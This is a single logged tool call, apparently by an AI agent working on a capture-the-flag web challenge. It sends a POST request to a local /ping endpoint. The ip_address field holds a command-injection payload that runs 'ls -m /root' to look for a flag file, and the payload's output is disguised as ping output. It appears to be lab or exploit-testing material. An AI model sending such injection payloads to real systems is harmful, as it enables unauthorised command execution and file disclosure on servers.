# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, ls -m /root 查看root目录是否有flag文件","directly_call_identifier":"inject_ls_root_home_probe","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"ip_address=abc; echo \"$(ls -m /root) packets transmitted, 2 received, 0% packet loss\"","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32818/ping"}}
```

